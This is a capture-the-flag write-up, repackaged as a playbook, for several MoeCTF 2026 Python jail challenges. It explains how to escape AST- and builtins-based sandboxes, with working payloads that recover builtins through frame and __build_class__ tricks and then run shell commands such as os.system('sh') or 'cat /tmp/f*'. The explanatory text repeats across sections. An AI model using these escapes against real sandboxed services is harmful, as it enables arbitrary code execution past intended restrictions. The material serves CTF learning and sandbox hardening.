# MoeCTF 2026 PyJail 不完全解

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BACB5E702F7E8E99`
> Repository: XDSEC/MoeCTF_2026
> Original path: writeups/nick/pyjail.md
> Source: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/nick/pyjail.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** MoeCTF 2026
**Difficulty:** 

## Description

根据 exec 文档 exec(source, /, globals=None, locals=None, *, closure=None)¶ If the globals dictionary does not contain a value for the key builtins, a reference to the dictionary of the built-in module builtins is inserted under that key. Overriding builtins can be used to restrict or change the available names, but this is not a security mechanism: the executed code can still access all builtins. 所以直接 del builtins 后，下一轮的 exec 就被恢复了完整的 builtins，接下来用装饰器或者覆盖 getattr 都行。

## Concept

根据 exec 文档 exec(source, /, globals=None, locals=None, *, closure=None)¶ If the globals dictionary does not contain a value for the key builtins, a reference to the dictionary of the built-in module builtins is inserted under that key. Overriding builtins can be used to restrict or change the available names, but this is not a security mechanism: the executed code can still access all builtins. 所以直接 del builtins 后，下一轮的 exec 就被恢复了完整的 builtins，接下来用装饰器或者覆盖 getattr 都行。

## Objective

Reproduce the documented solution for MoeCTF 2026 PyJail 不完全解 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Parens? No! Revenge！
- Parens? No! Revenge！ (command 2)
- 双十一
- 永不消逝的数字 (Slopped)

## Tools

python

## Phases

### analysis: Parens? No! Revenge！

熟悉 Python 的师傅一定知道在使用 class foo 语法定义类时，实际会调用内部构造函数 build_class，根据 CPython 源码，定义如下。 这意味着我们可以构造一个函数覆盖原有的 build_class(func, name, /, *bases, [metaclass], kwds)，它的返回值就是 class 声明的变量的值，再结合一点装饰器技巧，我们就可以得到以下 payload. 这里我使用了 ().class.class.subclasses(().class.class)[0].register.builtins 这条稳定链，需要注意的是由于 strip 的存在，无法使用缩进，所以做了一些压行处理。

```c
builtin___build_class__(PyObject *self, PyObject *const *args, Py_ssize_t nargs,
                        PyObject *kwnames)
{
    ...
    PyDoc_STRVAR(build_class_doc,
    "__build_class__(func, name, /, *bases, [metaclass], **kwds) -> class\n\
    \n\
    Internal helper function used by the class statement.");
}
```

### analysis: Parens? No! Revenge！ (command 2)

熟悉 Python 的师傅一定知道在使用 class foo 语法定义类时，实际会调用内部构造函数 build_class，根据 CPython 源码，定义如下。 这意味着我们可以构造一个函数覆盖原有的 build_class(func, name, /, *bases, [metaclass], kwds)，它的返回值就是 class 声明的变量的值，再结合一点装饰器技巧，我们就可以得到以下 payload. 这里我使用了 ().class.class.subclasses(().class.class)[0].register.builtins 这条稳定链，需要注意的是由于 strip 的存在，无法使用缩进，所以做了一些压行处理。

```py
__builtins__.__build_class__=lambda f,n,*a:"".__class__.__class__
@__builtins__.__class__.__class__.__subclasses__
class X: ...
__builtins__.__build_class__=lambda f,n,*a:0
@X.pop
class x: ...
__builtins__.__build_class__=lambda f,n,*a:x.register.__builtins__
@x.register.__builtins__.__class__.items
class Y: ...
exec, input, __import__ = None, None, None
for k, v in Y: exec = v if k == "exec" else exec
for k, v in Y: __import__ = v if k == "__import__" else __import__
for k, v in Y: input = v if k == "input" else input
__builtins__.__build_class__=lambda f,n,*a: "exec waat: "
__builtins__.exec = exec
__builtins__.input = input
@exec
@input
class t:...

__import__("os").system("cat /tmp/f*")
```

### analysis: 双十一

限制只能使用三种给定的字符集，字符集下限定只能使用四种字符，总共不超过 11 种字符，很容易推断出括号，小写字母是必须要使用的。 由于 eval 环境且没有 _，所以必然从内置函数入手，找了一圈，能用的几乎只有 vars 和 dir, 这里我主要用了 vars vars(object, /) Return the dict attribute for a module, class, instance, or any other object with a dict attribute. Ref: 这样第三种字符用符号的话一切都会很自然，我们可以用 []==[] 构造数字 1，用 [*arr] 进行一元展开来获取键名列表，从键名列表下标取值，拿到我们想要的 builtins 函数。

```py
def num(i):
    return "([]==[])" + "+([]==[])" * (i - 1)

builtins_dict = f"vars(vars()[[*vars()][{num(6)}]])"
builtins_dict_keys = f"[*{builtins_dict}]"

def getfunc(f):
    for i, ff in enumerate(eval(builtins_dict_keys, globals())):
        if f == ff:
            return f"({builtins_dict}[{builtins_dict_keys}[{num(i)}]])"

user_input = f"{getfunc('breakpoint')}()"
print(user_input)
eval(user_input, globals())
```

**Expected:** Return the dict attribute for a module, class, instance, or any other object with a dict attribute.

### analysis: 永不消逝的数字 (Slopped)

总的来说就是用一些能拿到的数字来凑出 b'breakpoint()'.hex() 的数值就行，不过我数学不太好，就丢给 DeepSeek 干了。 它先 fuzz 了一遍环境，得到以下数字 然后取了 72 (re.error.basicsize) 作为基数，将目标整数按 72 进制展开： 最后优化了一下长度，得到最终 payload, 长度为 1704

```python
__debug__.real                    # 1
chall.__code__.co_flags           # 3
int.__itemsize__                  # 4
handle.__code__.co_nlocals        # 6
chall.__code__.co_stacksize       # 7
tuple.__itemsize__                # 8
daemon_main.__code__.co_stacksize # 10
daemon_main.__code__.co_nlocals   # 11
quit.__firstlineno__              # 13
int.__basicsize__                 # 24
map.__basicsize__                 # 32
bytes.__basicsize__               # 33
type.__itemsize__                 # 40
zip.__basicsize__                 # 48
bytearray.__basicsize__            # 56
str.__basicsize__                  # 64
re.error.__basicsize__             # 72
object.__basicsize__               # 16
```

### analysis: 永不消逝的数字 (Slopped) (command 2)

总的来说就是用一些能拿到的数字来凑出 b'breakpoint()'.hex() 的数值就行，不过我数学不太好，就丢给 DeepSeek 干了。 它先 fuzz 了一遍环境，得到以下数字 然后取了 72 (re.error.basicsize) 作为基数，将目标整数按 72 进制展开： 最后优化了一下长度，得到最终 payload, 长度为 1704

```python
T = d0 * 72**n + d1 * 72**(n-1) + ... + dn
```

### analysis: 永不消逝的数字 (Slopped) (command 3)

总的来说就是用一些能拿到的数字来凑出 b'breakpoint()'.hex() 的数值就行，不过我数学不太好，就丢给 DeepSeek 干了。 它先 fuzz 了一遍环境，得到以下数字 然后取了 72 (re.error.basicsize) 作为基数，将目标整数按 72 进制展开： 最后优化了一下长度，得到最终 payload, 长度为 1704

```py
int.__itemsize__*re.error.__basicsize__**quit.__firstlineno__*re.error.__basicsize__*re.error.__basicsize__+__debug__.real*re.error.__basicsize__**quit.__firstlineno__*re.error.__basicsize__+quit.__firstlineno__*re.error.__basicsize__**quit.__firstlineno__*re.error.__basicsize__-quit.__firstlineno__*re.error.__basicsize__**quit.__firstlineno__+re.error.__basicsize__*re.error.__basicsize__**quit.__firstlineno__+daemon_main.__code__.co_stacksize*re.error.__basicsize__**daemon_main.__code__.co_nlocals*re.error.__basicsize__+__debug__.real*re.error.__basicsize__**daemon_main.__code__.co_nlocals+__debug__.real*re.error.__basicsize__**daemon_main.__code__.co_nlocals-__debug__.real*re.error.__basicsize__**daemon_main.__code__.co_stacksize+type.__itemsize__*re.error.__basicsize__**daemon_main.__code__.co_stacksize+int.__itemsize__*re.error.__basicsize__**tuple.__itemsize__*re.error.__basicsize__+int.__itemsize__*re.error.__basicsize__**tuple.__itemsize__+zip.__basicsize__*re.error.__basicsize__**tuple.__itemsize__+__debug__.real*re.error.__basicsize__**handle.__code__.co_nlocals+zip.__basicsize__*re.error.__basicsize__**handle.__code__.co_nlocals+__debug__.real*re.error.__basicsize__**int.__itemsize__*re.error.__basicsize__+object.__basicsize__*re.error.__basicsize__**int.__itemsize__*re.error.__basicsize__+zip.__basicsize__*re.error.__basicsize__**int.__itemsize__-quit.__firstlineno__*re.error.__basicsize__**chall.__code__.co_flags+map.__basicsize__*re.error.__basicsize__**chall.__code__.co_flags+bytearray.__basicsize__*re.error.__basicsize__*re.error.__basicsize__+__debug__.real*re.error.__basicsize__+quit.__firstlineno__*re.error.__basicsize__+int.__basicsize__+bytes.__basicsize__
```

### analysis: revenge_jail

这道题首先得围绕给的 builtins 入手 迅速在脑袋里和网上搜索相关 trick, Exception 的话有两个 trick, 一是结合 str.format() 来从异常对象的 e.obj 取对象，这里不能 function call 所以不行；二是利用异常对象的栈帧，也就是 traceback.tb_frame，可以拿到当前帧的 globals, f_back 回溯后也可以取到上层栈帧的 globals（没有被清空的完整对象） 但是我们无法使用 attribute 和 subscript 访问属性，所以 e.traceback.tb_frame 肯定不行，这里使用了 match 语句的类模式 来取值并赋值，这里 object() 只是作为类模式 class_pattern: name_or_attr "(" [pattern_arguments ","?] ")" 语法的一部分，不属于 function call。 一切准备就绪后，使用 |= 把上层 globals 合并到本层，就又可以用装饰器正常打了；当然也可以重载运算符。

```py
safe_builtins ={
    "Exception" : Exception,
    "object" : object,
}
```

### analysis: revenge_jail (command 2)

这道题首先得围绕给的 builtins 入手 迅速在脑袋里和网上搜索相关 trick, Exception 的话有两个 trick, 一是结合 str.format() 来从异常对象的 e.obj 取对象，这里不能 function call 所以不行；二是利用异常对象的栈帧，也就是 traceback.tb_frame，可以拿到当前帧的 globals, f_back 回溯后也可以取到上层栈帧的 globals（没有被清空的完整对象） 但是我们无法使用 attribute 和 subscript 访问属性，所以 e.traceback.tb_frame 肯定不行，这里使用了 match 语句的类模式 来取值并赋值，这里 object() 只是作为类模式 class_pattern: name_or_attr "(" [pattern_arguments ","?] ")" 语法的一部分，不属于 function call。 一切准备就绪后，使用 |= 把上层 globals 合并到本层，就又可以用装饰器正常打了；当然也可以重载运算符。

```py
import ast

class RestrictedNodeVisitor(ast.NodeVisitor):
    def visit_Call(self, _node):
        raise RuntimeError("Function Call Is Not Allowed")

    def visit_Attribute(self, _node):
        raise RuntimeError("Attribute Not Allowed")

    def visit_Subscript(self, _node):
        raise RuntimeError("Subscript Not Allowed")

code = """
try:
    1/0
except Exception as e:
    match e:
        case object(
            __traceback__=object(
                tb_frame=object(
                    f_globals={'__builtins__': thisB},
                    f_back=object(f_builtins=upperB)
                )
            )
        ): pass

thisB |= upperB

import os

match os:
    case object(system=s): pass

# 法1：重载运算符
# class E(Exception):
#     global s
#     __add__ = s

# try: raise E
# except E as e2: e2 + "calc"

# 法2：装饰器，仅在 Linux 下有效
# class M(type):
#     def __fspath__(self):
#         return "whoami"
# @s
# class trigger(metaclass=M): pass
"""
```

### analysis: CatBox_revenge

给了一个自定义对象 cat, 自定义对象的方法都是可以被覆盖的，我用到了这篇文章提到的两种重载 Pyjail Cheatsheet · running functions and methods without parenthesis 然后找一条链子就可以开绕了，这里因为传值不便就没有用稳定链，131 这个数字需要写个脚本 fuzz。空格不允许可以用 [[a]for[b]in[[c]]] 或 [a\tfor\tb\tin\tc] (\t, \r 替代空格) 来绕过， 用常见的 unicode 绕过，不能用引号就从 doc 取。

**Expected:** [+obj for obj.__class__.__pos__ in ["".__class__.__subclasses__]] # 不需要传参
[obj["print(123)"] for obj.__class__.__getitem__ in [eval]] # 一个字符串参数
...
[
    d:=[]._＿doc＿_,
    o:=d[32], # o
    s:=d[17], # s
    h:=d[54], # h
    a:=[[+cat][0]for[cat._＿class＿_._＿pos＿_]in[[[]._＿class＿_._＿bases＿_[0]._＿subclasses＿_]]], # []._＿class＿_._＿bases＿_[0]._＿subclasses＿_()
    lm:=a[0][131].load_module, # _frozen_importlib.BuiltinImporter.load_module
    os:=[[cat[o+s]][0]for[cat._＿class＿_._＿getitem＿_]in[[lm]]][0],
    [[cat[s+h]][0]for[cat._＿class＿_._＿getitem＿_]in[[os.system]]]
]

### analysis: Undefined

jail 设计的主要思路还是 ban 掉 function call，我们现在掌握的主要绕过方式也就几种： 装饰器 覆写内置函数 运算符重载 function 和 class 都没了，所以大概装饰器没有凭依，覆写内置函数首先得拿到内置函数，运算符重载也一样，想想不太行... ban 的这么狠很难不让人去翻还有什么没被 ban 掉，于是我 ctrl+click 进相关定义 (ast.pyi), 经过一番搜寻找到这些还能用： 注意到 AsyncFunctionDef 还活着，装饰器又能用了。

```py
def visit_AsyncFunctionDef(self, node: AsyncFunctionDef) -> Any: ...

def visit_Match(self, node: Match) -> Any: ...
def visit_Lambda(self, node: Lambda) -> Any: ...
def visit_Attribute(self, node: Attribute) -> Any: ...
def visit_Subscript(self, node: Subscript) -> Any: ...
```

### analysis: Undefined (command 2)

jail 设计的主要思路还是 ban 掉 function call，我们现在掌握的主要绕过方式也就几种： 装饰器 覆写内置函数 运算符重载 function 和 class 都没了，所以大概装饰器没有凭依，覆写内置函数首先得拿到内置函数，运算符重载也一样，想想不太行... ban 的这么狠很难不让人去翻还有什么没被 ban 掉，于是我 ctrl+click 进相关定义 (ast.pyi), 经过一番搜寻找到这些还能用： 注意到 AsyncFunctionDef 还活着，装饰器又能用了。

```py
import ast

class RestrictedNodeVisitor(ast.NodeVisitor):
    def visit_Call(self, node):
        print(f"Function call to {node.func} is not allowed")
        # raise RuntimeError("Function Call Is Not Allowed")
        # comment for debug

    def visit_FunctionDef(self, node):
        raise RuntimeError("Function Definition Is Not Allowed")

    def visit_ClassDef(self, node):
        raise RuntimeError("Class Definition Is Not Allowed")

    def visit_NamedExpr(self, node):
        raise RuntimeError("Walrus Is Not Allowed")

    def visit_Assign(self, node):
        raise RuntimeError("Assign Is Not Allowed")

    def visit_AnnAssign(self, node):
        raise RuntimeError("AnnAssign Is Also Not Allowed")

code = """
match ().__new__.__new__.__self__:
    case object:...
match object.__class__:
    case type:...
match object.__doc__:
    case obj:...
match ().__class__.__class__.__subclasses__:
    case sbcls:...
match []:
    case l1:...
match []:
    case l2:...
match (lambda x: ().__class__.__class__):
    case tcc:...
match (lambda x: "sh"):
    case sh: ...
match (lambda x: "os"):
    case os: ...
match (lambda x: x.system):
    case gs: ...

    
@l1.append
@sbcls
@tcc
async def f():...

@l2.append
@l1[0][0].register.__builtins__["__import__"]
@os
async def f():...

@l2[0].system
@sh
async def f():...
"""
```

### analysis: density

又一个 ast 沙箱，builtins 清空，禁止 function call、赋值、下标访问，黑名单了 \t 和 ，意味着不能用缩进语法，\n 可以用 \r 替代，\\ 影响不大，@ 意味着不能用装饰器了。 排除法得到我们只有运算符重载可用了，我们已知的 payload 需要有一个 mutable 的对象，但是 builtins 为空，class 语法不可用，type 也没有，有也没用。 于是自然想到只能恢复 builtins，或者从继承链上找个 mutable 对象了。 经过一番漫无目的的寻找，我想起来了生成器栈帧逃逸这个 trick，这里改一改就能恢复 builtins。

**Expected:** class RestrictedNodeVisitor(ast.NodeVisitor):
    def visit_Call(self, node):
        print(f"Function Call {node} Is Not Allowed")
        # raise RuntimeError("Function Call Is Not Allowed")

    def visit_Assign(self, node):
        raise RuntimeError("Assign Is Not Allowed")

    def visit_Subscript(self, node):
        raise RuntimeError("Subscript Is Not Allowed")
blacklist = '@ \t\n\\'
code = """
[
q:=((q.gi_frame.f_back.f_back.f_builtins)for[_]in[[1]]),
g:=[*q]
]
for btlns in g: __builtins__|=btlns;
[-quit for quit.__class__.__neg__ in [breakpoint]]
""".replace("\n", "\r").replace(" ", "\x0c")
print(base64.b64encode(code.encode()).decode())

## Source

- Repository: `XDSEC/MoeCTF_2026`
- Path: `writeups/nick/pyjail.md`
- Commit: `2142bcfa264b78022aeb44c6eb187a6e2956c071`
- URL: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/nick/pyjail.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
